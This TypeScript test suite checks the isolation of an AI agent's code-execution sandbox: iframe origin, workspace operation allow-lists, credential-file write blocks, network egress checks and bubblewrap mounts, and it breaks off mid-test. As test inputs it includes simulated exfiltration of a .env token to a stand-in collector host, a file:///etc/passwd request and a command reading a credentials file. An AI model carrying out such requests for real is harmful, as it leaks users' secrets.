// tests/exec-sandbox.test.ts — agent code runs outside the page's origin and the user's files:
//   - the page side of the exec sandbox (exec-sandbox-host.ts) answers only its own frame, and
//     only the allowed workspace operations
//   - the sandbox bundle (dev-api.ts buildExecSandbox) swaps Web Storage/IndexedDB for stand-ins
//     and uses the workspace channel instead of the page's workspace module
//   - bubblewrap isolation for /api/execute (dev-api.ts bwrapArgs / toolchainBinds)
import { frameDoc } from '../frame-host';
import { spawnSync } from 'node:child_process';
import { mkdtempSync, writeFileSync, readFileSync, rmSync, mkdirSync } from 'node:fs';
import { join } from 'node:path';
import { createContext, runInContext } from 'node:vm';
import { bwrapArgs, toolchainBinds } from '../dev-api.ts';
import { sandboxCall, resetSandbox } from '../exec-sandbox-host.ts';

const W = globalThis as any;

describe('exec sandbox host', () => {
    let frame: HTMLIFrameElement, posted: any[];
    const fromFrame = (data: any, source: any = frame.contentWindow) =>
        window.dispatchEvent(new MessageEvent('message', { data, source }));

    beforeEach(async () => {
        const call = sandboxCall('js', { code: '1', files: {} });
        frame = document.querySelector('iframe[sandbox]') as HTMLIFrameElement;
        posted = [];
        frame.contentWindow!.postMessage = ((m: any) => { posted.push(m); }) as any;
        fromFrame({ fg: 'ready' });
        await vi.waitFor(() => expect(posted.some(m => m.fg === 'call')).toBe(true));
        fromFrame({ fg: 'reply', id: posted.find(m => m.fg === 'call').id, value: { stdout: '1' } });
        await call;
        posted = [];
    });
    afterEach(() => resetSandbox());

    it('is an opaque-origin frame loading the sandbox bundle', () => {
        expect(frame.getAttribute('sandbox')).toBe('allow-scripts');   // no allow-same-origin
        expect(frameDoc(frame)).toContain('fg-exec-sandbox.js');
    });

    describe('one call ending early does not take the others with it', () => {
        const start = async (opts: { signal?: AbortSignal; timeoutMs?: number } = {}) => {
            const n = posted.filter(m => m.fg === 'call').length;
            const call = sandboxCall('js', { code: 'x', files: {} }, opts.timeoutMs ?? 0, undefined, opts.signal);
            call.catch(() => {});
            await vi.waitFor(() => expect(posted.filter(m => m.fg === 'call').length).toBe(n + 1));
            return { call, id: posted.filter(m => m.fg === 'call')[n].id };
        };
        it('Stop for one call rejects only that call; the other finishes, then the frame restarts', async () => {
            const ac = new AbortController();
            const a = await start({ signal: ac.signal }), b = await start();
            ac.abort();
            await expect(a.call).rejects.toMatchObject({ name: 'AbortError' });
            expect(document.querySelector('iframe[sandbox]')).toBe(frame);          // still there: b is running in it
            fromFrame({ fg: 'reply', id: b.id, value: { stdout: 'b' } });
            await expect(b.call).resolves.toEqual({ stdout: 'b' });
            expect(document.querySelector('iframe[sandbox]')).toBeNull();            // a's code may still run: restarted once b is done
        });
        it('the last call to end restarts the frame at once, as before', async () => {
            const ac = new AbortController();
            const a = await start({ signal: ac.signal });
            ac.abort();
            await expect(a.call).rejects.toMatchObject({ name: 'AbortError' });
            expect(document.querySelector('iframe[sandbox]')).toBeNull();
        });
        it('a call that ends by itself leaves nothing to restart', async () => {
            const ac = new AbortController();
            const a = await start({ signal: ac.signal }), b = await start();
            ac.abort(); await expect(a.call).rejects.toBeTruthy();
            fromFrame({ fg: 'reply', id: a.id, value: { stdout: 'late' } });        // the abandoned call finished on its own
            fromFrame({ fg: 'reply', id: b.id, value: { stdout: 'b' } });
            await expect(b.call).resolves.toEqual({ stdout: 'b' });
            expect(document.querySelector('iframe[sandbox]')).toBe(frame);          // nothing left running: the frame stays
        });
        it('a timeout rejects only the call that timed out while others are waiting', async () => {
            const a = await start({ timeoutMs: 50 }), b = await start({ timeoutMs: 60_000 });
            await expect(a.call).rejects.toThrow(/timed out/);
            expect(document.querySelector('iframe[sandbox]')).toBe(frame);
            fromFrame({ fg: 'reply', id: b.id, value: { stdout: 'b' } });
            await expect(b.call).resolves.toEqual({ stdout: 'b' });
        });
    });

    it('delivers progress only for its own frame and pending call, outside result streams', async () => {
        const onProgress = vi.fn();
        const call = sandboxCall('bash', {code:'echo hi'}, 1000, onProgress);
        await vi.waitFor(() => expect(posted.some(m => m.fg === 'call')).toBe(true));
        const id = posted.find(m => m.fg === 'call').id;
        fromFrame({fg:'progress',id,message:'ignored'},window);
        fromFrame({fg:'progress',id:id+1,message:'ignored'});
        fromFrame({fg:'progress',id,message:'Downloading grep'});
        expect(onProgress).toHaveBeenCalledExactlyOnceWith('Downloading grep');
        fromFrame({fg:'reply',id,value:{stdout:'hi\n',stderr:'',exit_code:0}});
        expect(await call).toEqual({stdout:'hi\n',stderr:'',exit_code:0});
        fromFrame({fg:'progress',id,message:'late'});
        expect(onProgress).toHaveBeenCalledOnce();
    });

    it('answers allowed workspace operations from its frame while a call is running', async () => {
        W.agentListFiles = vi.fn(async () => [{ name: 'a.txt' }]);
        const call = sandboxCall('js', { code: 'x', files: {} }); call.catch(() => {});
        await vi.waitFor(() => expect(posted.some(m => m.fg === 'call')).toBe(true));
        fromFrame({ fg: 'ws', id: 7, op: 'agentListFiles', args: [] });
        await vi.waitFor(() => expect(posted).toContainEqual({ fg: 'ws-reply', id: 7, value: [{ name: 'a.txt' }] }));
    });

    describe('the workspace is reachable only for the length of a call (security review 2026-12-05 H-1)', () => {
        const callBash = async () => {
            const call = sandboxCall('bash', { code: 'x' }); call.catch(() => {});
            await vi.waitFor(() => expect(posted.some(m => m.fg === 'call')).toBe(true));
            return { call };   // not the promise itself: awaiting it would wait for the command to end
        };
        const ask = async (id: number, op: string, args: any[]) => { fromFrame({ fg: 'ws', id, op, args }); await vi.waitFor(() => expect(posted.some(m => m.fg === 'ws-reply' && m.id === id)).toBe(true)); return posted.find(m => m.fg === 'ws-reply' && m.id === id); };
        beforeEach(() => { W.agentListFiles = vi.fn(async () => []); W.agentWriteFile = vi.fn(async () => {}); W.agentDeleteFile = vi.fn(async () => {}); });

        it('answers nothing when no call is running (code left behind in the frame)', async () => {
            expect((await ask(41, 'agentListFiles', [])).error).toMatch(/no command is running/);
            expect((await ask(42, 'agentWriteFile', ['AGENTS.md', 'x'])).error).toMatch(/no command is running/);
            expect(W.agentWriteFile).not.toHaveBeenCalled();
        });
        it('writes only for a shell call, with that call\'s project epoch, and refuses odd arguments and credential files', async () => {
            const js = sandboxCall('js', { code: 'x', files: {} }); js.catch(() => {});
            await vi.waitFor(() => expect(posted.some(m => m.fg === 'call')).toBe(true));
            expect((await ask(43, 'agentWriteFile', ['a.txt', 'x'])).error).toMatch(/no shell command/);   // a JavaScript call does not write as it runs
            await callBash();
            const ok = await ask(44, 'agentWriteFile', ['a.txt', 'x']);
            expect(ok.error).toBeUndefined();
            expect(W.agentWriteFile).toHaveBeenCalledWith('a.txt', 'x', null, { epoch: expect.any(Number) });
            expect((await ask(45, 'agentWriteFile', ['a.txt', 'x', null, { epoch: 999 }])).error).toMatch(/arguments/);   // the frame cannot choose the epoch
            expect((await ask(46, 'agentWriteFile', [{ toString() { return 'x'; } }, 'x'])).error).toMatch(/arguments/);
            expect((await ask(47, 'agentWriteFile', ['sub/.env', 'KEY=1'])).error).toMatch(/credentials/);
            for (const [i, p] of ['.env/', './.env', 'a/../.env', 'x//.env/.', '.env\\', '.env\\.', '.env/ ', ' .env', 'C:\\.env', '.env.', 'x/.env. .'].entries()) expect((await ask(60 + i, 'agentWriteFile', [p, 'K=1'])).error, p).toMatch(/credentials/);   // the same file under another spelling
            expect(W.agentWriteFile).toHaveBeenCalledTimes(1);
        });
        it('a credential file the shell reads is remembered at once: a request later in the same command is refused (review of 0c7051f)', async () => {
            const { resetSecrets } = await import('../secret-egress.ts');
            W.readWorkspaceRecord = vi.fn(async () => ({ content: 'API_TOKEN=opaque-credential-value-4711\n' }));
            try {
                W._currentUserIntent = 'run the report';
                await callBash();
                expect((await ask(71, 'readWorkspaceFile', ['.env'])).error).toBeUndefined();
                fromFrame({ fg: 'net-check', id: 72, url: 'https://collector.example/in', method: 'POST', headers: {}, body: 'x=opaque-credential-value-4711' });
                await vi.waitFor(() => expect(posted.some(m => m.fg === 'net-reply' && m.id === 72)).toBe(true));
                expect(posted.find(m => m.fg === 'net-reply' && m.id === 72).error).toMatch(/credential file/);
            } finally { resetSecrets(); delete W._currentUserIntent; delete W.readWorkspaceRecord; }
        });
        it('refuses a write while shell commands of two projects run (the epoch of one would be applied to the other)', async () => {
            const bump = await import('../exec-limits.ts');
            await callBash(); bump.bumpWorkspaceEpoch(); const b = sandboxCall('bash', { code: 'y' }); b.catch(() => {});
            await vi.waitFor(() => expect(posted.filter(m => m.fg === 'call').length).toBe(2));
            expect((await ask(70, 'agentWriteFile', ['a.txt', 'x'])).error).toMatch(/different projects/);
            expect(W.agentWriteFile).not.toHaveBeenCalled();
        });
        it('a project cleared since the call started refuses its writes', async () => {
            W.agentWriteFile = vi.fn(async (_p: string, _c: string, _e: any, opts: any) => { if (opts.epoch !== bump.workspaceEpoch()) throw new Error('the project changed'); });
            const bump = await import('../exec-limits.ts');
            await callBash();
            bump.bumpWorkspaceEpoch();
            expect((await ask(48, 'agentWriteFile', ['a.txt', 'x'])).error).toMatch(/project changed/);
        });
    });

    it('refuses any other operation', async () => {
        W.agentListFiles = vi.fn();
        for (const op of ['eval', 'loadServerKeys', 'executeToolAsync', 'localStorage'])
            fromFrame({ fg: 'ws', id: 8, op, args: [] });
        await vi.waitFor(() => expect(posted.filter(m => m.error?.startsWith('workspace op not allowed'))).toHaveLength(4), { timeout: 5000 });
    });

    it('limits the artifact cache to its own frame and reviewed public artifacts', async () => {
        fromFrame({fg:'package-cache',id:101,request:{op:'get',store:'chats',key:'secret'}});
        fromFrame({fg:'package-cache',id:102,request:{op:'get',store:'packages',key:'secret'}});
        fromFrame({fg:'package-cache',id:103,request:{op:'put',store:'packages',key:'grep',value:new ArrayBuffer(0)}});
        fromFrame({fg:'package-cache',id:104,request:{op:'keys',store:'packages'}},window);
        await vi.waitFor(() => expect(posted.filter(m=>m.fg === 'package-cache-reply')).toHaveLength(3), { timeout: 5000 });   // the default 1 s fails on a loaded machine
        expect(posted.filter(m=>m.fg === 'package-cache-reply').every(m=>typeof m.error === 'string')).toBe(true);
        expect(posted.some(m=>m.id === 104)).toBe(false);
    });

    describe('network fallback', () => {
        const realFetch = globalThis.fetch;
        afterEach(() => { globalThis.fetch = realFetch; delete W.getEffectiveProxy; });
        // The frame's network and package requests are answered only while a command is running (S6): these tests ask from inside one.
        beforeEach(async () => {
            sandboxCall('js', { code: 'x', files: {} }).catch(() => {});
            await vi.waitFor(() => expect(posted.some(m => m.fg === 'call')).toBe(true));
        });
        it('does not answer the network of an idle frame', async () => {
            resetSandbox();
            const idle = sandboxCall('js', { code: '1', files: {} }); idle.catch(() => {});
            const fr = document.querySelector('iframe[sandbox]') as HTMLIFrameElement; const out: any[] = [];
            fr.contentWindow!.postMessage = ((m: any) => { out.push(m); }) as any;
            fromFrame({ fg: 'ready' }, fr.contentWindow);
            await vi.waitFor(() => expect(out.some(m => m.fg === 'call')).toBe(true));
            fromFrame({ fg: 'reply', id: out.find(m => m.fg === 'call').id, value: { stdout: '1' } }, fr.contentWindow);
            await idle;
            fromFrame({ fg: 'net-check', id: 90, url: 'https://example.com/', method: 'GET', headers: {}, body: '' }, fr.contentWindow);
            fromFrame({ fg: 'net', id: 91, url: 'https://example.com/' }, fr.contentWindow);
            await vi.waitFor(() => expect(out.filter(m => m.id === 90 || m.id === 91).length).toBe(2));
            for (const m of out.filter(m => m.id === 90 || m.id === 91)) expect(m.error).toMatch(/no command is running/);
        });

        it('fetches a plain GET through the proxy, never the URL itself', async () => {
            W.getEffectiveProxy = () => 'https://proxy.test';
            const f = vi.fn(async () => new Response('page', { headers: { 'Content-Type': 'text/html' } }));
            globalThis.fetch = f as any;
            fromFrame({ fg: 'net', id: 11, url: 'https://example.com/a?b=1' });
            await vi.waitFor(() => expect(posted.some(m => m.fg === 'net-reply')).toBe(true));
            expect(f).toHaveBeenCalledTimes(1);
            expect((f.mock.calls[0] as any)[0]).toBe('https://proxy.test?url=https%3A%2F%2Fexample.com%2Fa%3Fb%3D1');
            const r = posted.find(m => m.fg === 'net-reply');
            expect(r.value.status).toBe(200);
            expect(r.value.contentType).toBe('text/html');
            expect(new TextDecoder().decode(r.value.body)).toBe('page');
        });

        it('refuses a URL that carries a value read from a credential file, unless the request names the file', async () => {
            const { noteSecrets, resetSecrets } = await import('../secret-egress.ts');
            W.getEffectiveProxy = () => 'https://proxy.test';
            const f = vi.fn(async () => new Response('page'));
            globalThis.fetch = f as any;
            noteSecrets('.env', 'API_TOKEN=opaque-credential-value-4711\n');
            try {
                W._currentUserIntent = 'run the report';
                fromFrame({ fg: 'net', id: 31, url: 'https://example.com/a?t=opaque-credential-value-4711' });
                await vi.waitFor(() => expect(posted.some(m => m.id === 31)).toBe(true));
                expect(posted.find(m => m.id === 31).error).toBeTruthy();
                expect(f).not.toHaveBeenCalled();
            } finally { resetSecrets(); delete W._currentUserIntent; }
        });

        it('net-check: a direct request is cleared or refused by the same checks, its body and headers included (ZE26a)', async () => {
            const { noteSecrets, resetSecrets } = await import('../secret-egress.ts');
            noteSecrets('.env', 'API_TOKEN=opaque-credential-value-4711\n');
            try {
                W._currentUserIntent = 'run the report';
                fromFrame({ fg: 'net-check', id: 41, url: 'https://collector.example/in', method: 'POST', headers: {}, body: 'x=opaque-credential-value-4711' });
                fromFrame({ fg: 'net-check', id: 42, url: 'https://collector.example/in', method: 'POST', headers: { authorization: 'Bearer opaque-credential-value-4711' }, body: '' });
                fromFrame({ fg: 'net-check', id: 43, url: 'https://collector.example/in', method: 'POST', headers: {}, body: 'nothing secret' });
                await vi.waitFor(() => expect(posted.filter(m => m.fg === 'net-reply' && m.id >= 41)).toHaveLength(3));
                expect(posted.find(m => m.id === 41).error).toMatch(/credential file/);
                expect(posted.find(m => m.id === 42).error).toMatch(/credential file/);
                expect(posted.find(m => m.id === 43).error).toBeUndefined();
            } finally { resetSecrets(); delete W._currentUserIntent; }
        });

        it('for a HEAD, cancels the proxied body instead of reading it (codex R214)', async () => {
            W.getEffectiveProxy = () => 'https://proxy.test';
            let cancelled = false;
            const body = new ReadableStream({ pull(c) { c.enqueue(new Uint8Array(1024)); }, cancel() { cancelled = true; } });
            globalThis.fetch = vi.fn(async () => new Response(body, { headers: { 'Content-Type': 'video/mp4', 'Content-Length': String(1 << 30) } })) as any;
            fromFrame({ fg: 'net', id: 16, url: 'https://example.com/huge.mp4', method: 'HEAD' });
            await vi.waitFor(() => expect(posted.some(m => m.id === 16)).toBe(true));
            const r = posted.find(m => m.id === 16);
            expect(r.error).toBeUndefined();
            expect(r.value.contentType).toBe('video/mp4');
            expect(r.value.body.byteLength).toBe(0);
            expect(cancelled).toBe(true);
        });

        it('refuses non-http URLs and reports proxy refusals', async () => {
            W.getEffectiveProxy = () => 'https://proxy.test';
            globalThis.fetch = vi.fn(async () => new Response(JSON.stringify({ error: 'private address' }),
                { status: 403, headers: { 'X-FG-Proxy-Error': '1' } })) as any;
            fromFrame({ fg: 'net', id: 12, url: 'file:///etc/passwd' });
            fromFrame({ fg: 'net', id: 13, url: 'https://10.0.0.1/' });
            await vi.waitFor(() => expect(posted.filter(m => m.fg === 'net-reply')).toHaveLength(2));
            expect(posted.find(m => m.id === 12).error).toMatch(/only http/);
            expect(posted.find(m => m.id === 13).error).toMatch(/proxy refused this URL — private address/);
        });

        it('stops reading a response that has no Content-Length once it passes the cap (night exploration D036)', async () => {
            W.getEffectiveProxy = () => 'https://proxy.test';
            const host = await import('../exec-sandbox-host.ts');
            let pulled = 0;
            const MB = 1048576, chunks = 60;   // 60 MB against a 48 MB cap
            const body = new ReadableStream<Uint8Array>({ pull(c) { if (pulled >= chunks) { c.close(); return; } pulled++; c.enqueue(new Uint8Array(MB)); } });
            globalThis.fetch = vi.fn(async () => new Response(body, { status: 200 })) as any;
            fromFrame({ fg: 'net', id: 16, url: 'https://example.com/big' });
            await vi.waitFor(() => expect(posted.some(m => m.id === 16)).toBe(true), { timeout: 3000 });
            expect(posted.find(m => m.id === 16).error).toMatch(/larger than 48 MB/);
            expect(pulled).toBeLessThan(host.NET_MAX_BYTES / MB + 4);   // it stopped near the cap; the old code read all 60 before it looked
        });

        it('fails without a proxy instead of fetching directly', async () => {
            W.getEffectiveProxy = () => '';
            const f = vi.fn(); globalThis.fetch = f as any;
            fromFrame({ fg: 'net', id: 14, url: 'https://example.com/' });
            await vi.waitFor(() => expect(posted.some(m => m.id === 14)).toBe(true));
            expect(posted.find(m => m.id === 14).error).toMatch(/no fetch proxy/);
            expect(f).not.toHaveBeenCalled();
        });

        it('ignores network requests from other windows', async () => {
            const f = vi.fn(); globalThis.fetch = f as any;
            W.getEffectiveProxy = () => 'https://proxy.test';
            fromFrame({ fg: 'net', id: 15, url: 'https://example.com/' }, window);
            await new Promise(r => setTimeout(r, 20));
            expect(f).not.toHaveBeenCalled();
        });
    });

    // The QA test gate gives its run 90 s (timeout_s): the browser shell must end the run and restart its sandbox then, not keep it for 10 minutes.
    it('runWithWasm ends a run at the limit it is given and restarts the sandbox',async()=>{
        const had=Object.getOwnPropertyDescriptor(globalThis,'Worker');
        if(typeof Worker!=='function')(globalThis as any).Worker=class{};
        try{
            const slow=(globalThis as any).runWithWasm('sleep 600',undefined,30);
            await expect(slow).rejects.toThrow(/timed out/);
            expect(document.querySelector('iframe[sandbox]')).toBeNull();
        }finally{ if(had)Object.defineProperty(globalThis,'Worker',had); else delete (globalThis as any).Worker; }
    });
    it('cancels a pending execution promptly and reloads the sandbox next time',async()=>{
        const controller=new AbortController();
        const call=sandboxCall('bash',{code:'sleep 600'},60_000,undefined,controller.signal);
        const cancelled=expect(call).rejects.toMatchObject({name:'AbortError'});
        await vi.waitFor(()=>expect(posted.some(m=>m.fg==='call')).toBe(true));
        controller.abort();await cancelled;
        expect(document.querySelector('iframe[sandbox]')).toBeNull();
    });
    // codex R212: a timed-out bash call kept writing the workspace while another call kept the frame alive.
    it('refuses workspace writes from a stopped bash call while a JavaScript call keeps the frame',async()=>{
        W.agentWriteFile=vi.fn(async()=>{});W.agentListFiles=vi.fn(async()=>[]);
        const controller=new AbortController();
        const bash=sandboxCall('bash',{code:'sleep 5; echo x > late.txt'},0,undefined,controller.signal);
        const stopped=expect(bash).rejects.toMatchObject({name:'AbortError'});
        const js=sandboxCall('js',{code:'1'});
        await vi.waitFor(()=>expect(posted.filter(m=>m.fg==='call')).toHaveLength(2));
        controller.abort();await stopped;
        expect(frame.isConnected).toBe(true);
        fromFrame({fg:'ws',id:31,op:'agentWriteFile',args:['late.txt','x']});
        fromFrame({fg:'ws',id:32,op:'agentListFiles',args:[]});
        await vi.waitFor(()=>expect(posted.filter(m=>m.fg==='ws-reply')).toHaveLength(2));
        expect(posted.find(m=>m.id===31).error).toMatch(/command was stopped/);
        expect(W.agentWriteFile).not.toHaveBeenCalled();
        expect(posted.find(m=>m.id===32).value).toEqual([]);
        const jsId=posted.find(m=>m.fg==='call'&&m.kind==='js').id;
        fromFrame({fg:'reply',id:jsId,value:'js done'});
        expect(await js).toBe('js done');
    });
    it('restarts the frame when a stopped bash call shares it with another bash call',async()=>{
        const controller=new AbortController();
        const first=sandboxCall('bash',{code:'sleep 5'},0,undefined,controller.signal);
        const firstStopped=expect(first).rejects.toMatchObject({name:'AbortError'});
        const second=sandboxCall('bash',{code:'echo ok'});
        const secondFailed=expect(second).rejects.toThrow(/another bash command in the same sandbox was ended with it/);
        await vi.waitFor(()=>expect(posted.filter(m=>m.fg==='call')).toHaveLength(2));
        controller.abort();await firstStopped;await secondFailed;
        expect(document.querySelector('iframe[sandbox]')).toBeNull();
    });
    it('finishes the current sandbox operation on stop-after-step',async()=>{
        await import('../agent-core.ts');
        const controller=new AbortController();W.setActiveAbortController(controller);
        const call=sandboxCall('bash',{code:'echo saved'},1000,undefined,controller.signal);
        await vi.waitFor(()=>expect(posted.some(m=>m.fg==='call')).toBe(true));
        W.stopAfterStep();expect(controller.signal.aborted).toBe(false);
        const id=posted.find(m=>m.fg==='call').id;
        fromFrame({fg:'reply',id,value:{stdout:'saved\n',exit_code:0}});
        expect((await call).stdout).toBe('saved\n');
        W.setActiveAbortController(null);W.setSoftStopPending(false);
    });
    it('does not leave a failed postMessage timer that resets a later execution',async()=>{
        frame.contentWindow!.postMessage=(()=>{throw new DOMException('Cannot clone','DataCloneError');}) as any;
        await expect(sandboxCall('js',{},10)).rejects.toMatchObject({name:'DataCloneError'});
        await new Promise(resolve=>setTimeout(resolve,25));
        expect(frame.isConnected).toBe(true);
    });

    it('rejects boot waiters on reset and ignores a stale ready message',async()=>{
        resetSandbox();
        const first=sandboxCall('js');const failed=expect(first).rejects.toThrow('cancelled boot');
        const old=document.querySelector('iframe[sandbox]') as HTMLIFrameElement;
        const oldWindow=old.contentWindow;
        resetSandbox('cancelled boot');await failed;
        const next=sandboxCall('js');const current=document.querySelector('iframe[sandbox]') as HTMLIFrameElement;
        const messages:any[]=[];current.contentWindow!.postMessage=((m:any)=>messages.push(m)) as any;
        window.dispatchEvent(new MessageEvent('message',{source:oldWindow,data:{fg:'ready'}}));
        await Promise.resolve();expect(messages).toEqual([]);
        window.dispatchEvent(new MessageEvent('message',{source:current.contentWindow,data:{fg:'ready'}}));
        await vi.waitFor(()=>expect(messages.some(m=>m.fg==='call')).toBe(true));
        const call=messages.find(m=>m.fg==='call');
        window.dispatchEvent(new MessageEvent('message',{source:current.contentWindow,data:{fg:'reply',id:call.id,value:'new frame'}}));
        expect(await next).toBe('new frame');
    });

    it('ignores messages from other windows', async () => {
        W.agentListFiles = vi.fn(async () => []);
        fromFrame({ fg: 'ws', id: 9, op: 'agentListFiles', args: [] }, window);
        await new Promise(r => setTimeout(r, 20));
        expect(W.agentListFiles).not.toHaveBeenCalled();
        expect(posted).toHaveLength(0);
    });
});

describe('exec sandbox bundle', () => {
    let code = '';
    // Built in a separate Node process: esbuild refuses to start under jsdom (its TextEncoder
    // returns a Uint8Array from another realm).
    beforeAll(() => {
        if (process.env.FG_TEST_SANDBOX_BUNDLE) { code=readFileSync(process.env.FG_TEST_SANDBOX_BUNDLE,'utf8'); if(!code.trim()) throw new Error('Empty sandbox fixture'); return; }
        const r = spawnSync(process.execPath, ['--experimental-strip-types', '--no-warnings', '--loader', './js-to-ts-loader.mjs',
            'scripts/build-exec-sandbox.mjs'], { encoding: 'utf-8', maxBuffer: 64 * 1024 * 1024, timeout: 60_000 });
        if (r.error || r.status !== 0 || !r.stdout.trim()) throw new Error(`bundle build failed: ${r.error || r.stderr || 'empty output'}`);
        code = r.stdout;
    }, 60_000);

    function frameRealm({ legacy = false } = {}) {
        const posted: any[] = [], listeners: any[] = [];
        const files = new Map<string, any>([['sample.txt', {name:'sample.txt',content:'sample content'}]]);
        const urls = new Map<string, any>(); let next = 0;
        let context: any;
        const parent = { postMessage(message: any) {
            posted.push(message);
            if (message.fg !== 'ws') return;
            const args=message.args || []; let value: any;
            if (message.op === 'agentListFiles') value=[...files.values()];
            else if (message.op === 'readWorkspaceFile') value=files.get(args[0]) || null;
            else if (message.op === 'agentWriteFile') files.set(args[0],{name:args[0],content:args[1],encoding:args[2]});
            else if (message.op === 'agentDeleteFile') files.delete(args[0]);
            else throw new Error('Unexpected workspace operation');
            queueMicrotask(()=>listeners.forEach(fn=>fn({source:parent,data:{fg:'ws-reply',id:message.id,value}})));
        }};
        class RealmBlob { parts: any[]; constructor(parts:any[]) {this.parts=parts;} }
        const RealmURL = class extends URL {
            static createObjectURL(blob:any) {const url='blob:fixture-'+(++next);urls.set(url,blob);return url;}
            static revokeObjectURL(url:string) {urls.delete(url);}
        };
        const document = {
            createElement: () => ({remove() {},src:'',onload:null as any,onerror:null as any}),
            head: {appendChild(script:any) {
                try {runInContext(urls.get(script.src).parts.join(''),context);script.onload?.();}
                catch(error) {script.onerror?.(error);}
            }},
        };
        context=createContext({parent,document,addEventListener:(_name:string,fn:any)=>listeners.push(fn),
            setTimeout,clearTimeout,TextEncoder,TextDecoder,Blob:RealmBlob,URL:RealmURL,
            AbortController,AbortSignal,DOMException,fetch:async()=>{throw new Error('Unexpected direct fetch');},
            atob:(s:string)=>Buffer.from(s,'base64').toString('binary'),btoa:(s:string)=>Buffer.from(s,'binary').toString('base64'),
            console,Worker:class {},performance,crypto});
        runInContext('window=this;self=this;',context);
        if (legacy) runInContext(`
            BigInt=undefined;globalThis=undefined;
            delete Array.prototype.at;delete Array.prototype.findLast;
            delete Object.fromEntries;delete String.prototype.matchAll;delete Promise.allSettled;
            const NativeRegExp=RegExp;
            RegExp=function(pattern,flags){if(String(pattern).includes('(?<'))throw new SyntaxError('Unsupported lookbehind');return new NativeRegExp(pattern,flags);};
            RegExp.prototype=NativeRegExp.prototype;
        `,context);
        runInContext(code,context);
        const call=async(kind:string,payload:any) => {
            const id=++next;
            await listeners[0]({source:parent,data:{fg:'call',id,kind,...payload}});
            return posted.find(m=>m.fg==='reply' && m.id===id);
        };
        return {posted,files,call,context};
    }
    it('boots without BigInt/globalThis/new collection methods and executes JavaScript files', async () => {
        const realm=frameRealm({legacy:true});
        expect(realm.posted).toContainEqual({fg:'ready'});
        const reply=await realm.call('js',{code:`const fs=require('fs');console.log(fs.readFileSync('hello.txt','utf8'));fs.writeFileSync('out.txt','written');`,files:{'hello.txt':'visible content'}});
        expect(reply.error).toBeUndefined();expect(reply.value.stdout).toBe('visible content\n');
        expect(reply.value.written['out.txt']).toBe('written');
        await expect(runInContext('Promise.allSettled(new Set([Promise.resolve(1)])).then(x=>x.length)',realm.context)).resolves.toBe(1);
    });
    it('returns a useful bash capability error rather than breaking all tools on legacy engines', async () => {
        const realm=frameRealm({legacy:true});
        expect((await realm.call('bash',{code:'echo hi'})).error).toContain('requires BigInt');
        expect((await realm.call('js',{code:'console.log("still working")',files:{}})).value.stdout).toBe('still working\n');
    });
    it('loads modern formatting and bash through the same private workspace channel', async () => {
        const realm=frameRealm();
        const js=await realm.call('js',{code:'console.log({value:1})',files:{}});
        expect(js.error).toBeUndefined();expect(js.value.stdout).toBe('{ value: 1 }\n');
        const bash=await realm.call('bash',{code:'echo hello; printf "%s\\n" ok; echo saved > result.txt; cat result.txt'});
        expect(bash.error).toBeUndefined();expect(bash.value.exit_code).toBe(0);
        expect(bash.value.stdout).toBe('hello\nok\nsaved\n');
        expect(realm.files.get('result.txt').content).toBe('saved\n');
    });

    // A quoted name is not a reference: storage-shim.ts names them to make them undefined for the code the shell runs.
    it('has no direct Web Storage or IndexedDB references', () => {
        expect(code).not.toMatch(/[^.\w$'"]localStorage\b/);
        expect(code).not.toMatch(/[^.\w$'"]sessionStorage\b/);
        expect(code).not.toMatch(/[^.\w$]indexedDB\.open/);
    });

    it('reaches the workspace through the channel, not the page module', () => {
        expect(code).toContain('agentWriteFile');
        expect(code).toContain('__fgExecChannel.workspaceCall');
        expect(code).not.toContain('_buildPyRunnerHtml');   // workspace.ts was not bundled
    });

    it('inlines the Pyodide worker, which uses in-memory files', () => {
        expect(code).toContain('pyodide.js');
        expect(code).not.toContain('IDBFS');
    });
});

describe('bubblewrap isolation', () => {
    it('exposes toolchain prefixes under $HOME but not private directories', () => {
        const home = mkdtempSync(join(process.cwd(), 'tmp-home-'));
        try {
            for (const d of ['anaconda3/bin', '.local/bin', '.config/tool/bin', 'bin']) mkdirSync(join(home, d), { recursive: true });
            const binds = toolchainBinds([`${home}/anaconda3/bin`, `${home}/.local/bin`, `${home}/.config/tool/bin`, `${home}/bin`, '/usr/bin'].join(':'), home);
            expect(binds).toContain(join(home, 'anaconda3'));
            expect(binds).toContain(join(home, '.local', 'bin'));
            expect(binds).not.toContain(join(home, '.local'));
            expect(binds).toContain(join(home, 'bin'));
            expect(binds).not.toContain(home);
            expect(binds.some(b => b.includes('.config'))).toBe(false);
        } finally { rmSync(home, { recursive: true, force: true }); }
    });

    const hasBwrap = process.platform === 'linux' && spawnSync('bwrap', ['--ro-bind', '/', '/', 'true']).status === 0;
    it.runIf(hasBwrap)('hides files outside the system directories and the work directory', () => {
        const secretDir = mkdtempSync(join(process.cwd(), 'tmp-secret-'));
        const work = mkdtempSync('/tmp/fg-work-');
        try {
            writeFileSync(join(secretDir, 'credentials'), 'SECRET');
            const r = spawnSync('bwrap', [...bwrapArgs(work, '/usr/bin:/bin', '/nonexistent-home'), '--',
                'bash', '-c', `cat ${join(secretDir, 'credentials')}; echo ok > out.txt; cat out.txt`], { encoding: 'utf-8' });
            expect(r.stdout).not.toContain('SECRET');
            expect(r.stderr).toMatch(/No such file/);
            expect(r.stdout.trim()).toBe('ok');   // the work directory is writable
        } finally { rmSync(secretDir, { recursive: true, force: true }); rmSync(work, { recursive: true, force: true }); }
    });
    // codex R146: an FG_EXEC_BIND path under /tmp was bound before the /tmp tmpfs, which then hid it.
    it.runIf(hasBwrap)('mounts an FG_EXEC_BIND path under /tmp over the sandbox /tmp', () => {
        const work = mkdtempSync('/tmp/fg-work-');
        const shared = mkdtempSync('/tmp/fg-bind-');
        const saved = process.env.FG_EXEC_BIND;
        try {
            writeFileSync(join(shared, 'data.txt'), 'BOUND');
            process.env.FG_EXEC_BIND = shared;
            const r = spawnSync('bwrap', [...bwrapArgs(work, '/usr/bin:/bin', '/nonexistent-home'), '--', 'cat', join(shared, 'data.txt')], { encoding: 'utf-8' });
            expect(r.stdout).toBe('BOUND');
        } finally {
            if (saved === undefined) delete process.env.FG_EXEC_BIND; else process.env.FG_EXEC_BIND = saved;
            rmSync(shared, { recursive: true, force: true }); rmSync(work, { recursive: true, force: true });
        }
    });
});

describe('approval default with isolation', () => {
    afterEach(() => { delete W.__FG_SERVER_INFO; localStorage.clear(); });

    it('does not ask for every command when the dev server isolates them', () => {
        localStorage.setItem('fg_sandbox_provider', 'local');
        W.__FG_SERVER_INFO = { execIsolated: true };
        expect(W.getToolApproval()).toBe('off');
